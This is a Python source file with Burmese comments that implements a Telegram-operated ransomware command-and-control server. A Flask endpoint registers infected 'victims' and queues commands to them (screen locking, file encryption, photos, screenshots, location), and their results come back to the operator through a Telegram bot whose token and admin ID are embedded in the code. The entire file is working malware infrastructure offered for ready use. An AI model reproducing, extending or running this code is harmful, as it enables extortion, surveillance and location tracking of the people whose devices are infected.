# telegram_controller_bot.py
# ဒါကို Pydroid3 မှာ Run လိုက်ရုံပဲ ရပါပြီ
# ဒီ Bot က သားကောင် Client တွေအတွက် HTTP Server လည်းဖွင့်ပေးတယ်

import requests
import threading
import time
import json
import sys
from flask import Flask, request, jsonify

# ==========================================
# 📌 မင်း ဒီနေရာနှစ်ခုကို ပြင်ရမယ်
# ==========================================
BOT_TOKEN = "8531935288:AAF1dcs4HBfvJPACT_SGY37h3zebeIw3THk"  # @BotFather ဆီက ယူပါ
ADMIN_ID = "8256261854"  # @userinfobot ကိုသုံးပြီး ကိုယ့် ID ရှာပါ

# ==========================================
# 🧠 Configuration (မပြင်လဲရတယ်)
# ==========================================
PORT = 5050
BASE_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"

# သားကောင်တွေနဲ့ သူတို့ရဲ့ command တွေကို သိမ်းမယ်
victims = {}          # { "victim_id": {"name": ..., "last_seen": ...} }
command_queue = {}    # { "victim_id": ["command1", "command2"] }

# ==========================================
# 1️⃣ သားကောင် Client အတွက် HTTP Server
# ==========================================
app = Flask(__name__)

@app.route('/register', methods=['POST'])
def register():
    """Ransomware Client က ပထမဆုံး register လုပ်တဲ့အခါ ဒီနေရာကို လာမယ်"""
    data = request.json
    victim_id = data.get('id')
    victims[victim_id] = {
        "name": victim_id[:15],
        "last_seen": time.time(),
        "info": data
    }
    command_queue[victim_id] = []
    print(f"\n[✅ NEW VICTIM] {victim_id}")
    # Telegram ကို အသိပေးမယ်
    send_telegram_message(f"🔥 New victim connected!\nID: `{victim_id}`")
    return jsonify({"status": "ok"})

@app.route('/get_command/<victim_id>', methods=['GET'])
def get_command(victim_id):
    """Ransomware Client က command အသစ်ရှိလား လာမေးတဲ့အခါ"""
    if victim_id in command_queue and command_queue[victim_id]:
        cmd = command_queue[victim_id].pop(0)
        print(f"[📤 Command to {victim_id}] {cmd}")
        return jsonify({"command": cmd})
    return jsonify({"command": None})

@app.route('/send_result', methods=['POST'])
def send_result():
    """Ransomware Client က command ရလဒ်ကို ပြန်ပို့တဲ့အခါ"""
    data = request.json
    victim_id = data.get('id')
    result = data.get('result')
    print(f"[📥 Result from {victim_id}] {result[:100]}...")
    # Telegram ကို ရလဒ်ပို့မယ်
    send_telegram_message(f"📊 Result from `{victim_id}`:\n```\n{result[:500]}\n```")
    return jsonify({"status": "ok"})

@app.route('/update', methods=['POST'])
def update():
    """Screenshot, location, photo တွေ လာတဲ့အခါ"""
    data = request.json
    victim_id = data.get('id')
    data_type = data.get('type')
    value = data.get('value', '')
    print(f"[📸 {data_type.upper()}] from {victim_id}")
    # Telegram ကို ပုံသေးသေး ပို့မယ် (ဒါမှမဟုတ် link)
    send_telegram_message(f"📎 `{data_type}` received from `{victim_id}`")
    return jsonify({"status": "ok"})

# ==========================================
# 2️⃣ Telegram Bot အပိုင်း (command တွေ လက်ခံဖို့)
# ==========================================
def send_telegram_message(text):
    """သာမန် text message ကို admin ဆီပို့မယ်"""
    url = f"{BASE_URL}/sendMessage"
    payload = {
        "chat_id": ADMIN_ID,
        "text": text,
        "parse_mode": "Markdown"
    }
    try:
        requests.post(url, json=payload)
    except:
        pass

def send_telegram_photo(photo_url, caption=""):
    """သာမန် photo ကို admin ဆီပို့မယ်"""
    # (ဒီနေရာမှာ photo လက်ခံဖို့ စိတ်ကြိုက်ထပ်ထည့်နိုင်တယ်)
    pass

def get_updates(offset=None):
    """Telegram ဆီက လာတဲ့ update တွေကို ယူမယ်"""
    url = f"{BASE_URL}/getUpdates"
    params = {"timeout": 30}
    if offset:
        params["offset"] = offset
    try:
        response = requests.get(url, params=params)
        return response.json().get("result", [])
    except:
        return []

def send_command_to_victim(victim_id, command):
    """victim_id ဆီကို command ပို့ဖို့ command_queue ထဲထည့်မယ်"""
    if victim_id in command_queue:
        command_queue[victim_id].append(command)
        send_telegram_message(f"✅ Command `{command}` sent to `{victim_id}`")
        return True
    else:
        send_telegram_message(f"❌ Victim `{victim_id}` not found")
        return False

def process_telegram_command(update):
    """Telegram ကနေ command တွေ လက်ခံပြီး လုပ်ဆောင်မယ်"""
    message = update.get("message", {})
    chat_id = message.get("chat", {}).get("id")
    text = message.get("text", "").strip()
    
    # Admin မဟုတ်ရင် ignore
    if str(chat_id) != str(ADMIN_ID):
        send_telegram_message("⛔ You are not authorized to use this bot.")
        return
    
    if text == "/start":
        send_telegram_message("🔥 Ransomware Controller Bot is active!\n\nCommands:\n/victims - see victims\n/lock <id> - lock device\n/unlock <id> - unlock device\n/photo <id> - take photo\n/location <id> - get location\n/screenshot <id> - take screenshot")
    
    elif text == "/victims":
        if victims:
            msg = "📱 *Victims:*\n" + "\n".join([f"`{vid}`" for vid in victims.keys()])
            send_telegram_message(msg)
        else:
            send_telegram_message("No victims connected yet.")
    
    elif text.startswith("/lock "):
        vid = text.split()[1]
        send_command_to_victim(vid, "lock_screen")
    
    elif text.startswith("/unlock "):
        vid = text.split()[1]
        send_command_to_victim(vid, "unlock_screen")
    
    elif text.startswith("/photo "):
        vid = text.split()[1]
        send_command_to_victim(vid, "take_photo")
    
    elif text.startswith("/location "):
        vid = text.split()[1]
        send_command_to_victim(vid, "get_location")
    
    elif text.startswith("/screenshot "):
        vid = text.split()[1]
        send_command_to_victim(vid, "take_screenshot")
    
    elif text.startswith("/encrypt "):
        vid = text.split()[1]
        send_command_to_victim(vid, "encrypt_files")
    
    else:
        send_telegram_message("Unknown command. Type /start for help.")

def telegram_polling():
    """Telegram bot ကို အဆက်မပြတ် run မယ်"""
    last_update_id = 0
    while True:
        updates = get_updates(offset=last_update_id + 1)
        for update in updates:
            last_update_id = update.get("update_id", 0)
            process_telegram_command(update)
        time.sleep(1)

# ==========================================
# 3️⃣ စတင် Run မယ်
# ==========================================
def run_flask():
    """Flask server ကို run မယ် (Ransomware Client တွေ ချိတ်ဆက်ဖို့)"""
    app.run(host="0.0.0.0", port=PORT)

if __name__ == "__main__":
    print("="*50)
    print("🤖 TELEGRAM RANSOMWARE CONTROLLER")
    print("="*50)
    print(f"✅ Bot token: {BOT_TOKEN[:10]}...")
    print(f"👤 Admin ID: {ADMIN_ID}")
    print(f"🌐 HTTP Server: http://0.0.0.0:{PORT}")
    print("="*50)
    print("⚙️ Config for your Ransomware Client:")
    print(f"   SERVER_URL = 'http://YOUR_IP:{PORT}'")
    print("="*50)
    
    # Flask server ကို thread နဲ့ run မယ်
    flask_thread = threading.Thread(target=run_flask, daemon=True)
    flask_thread.start()
    
    # Telegram polling ကို main thread မှာ run မယ်
    telegram_polling()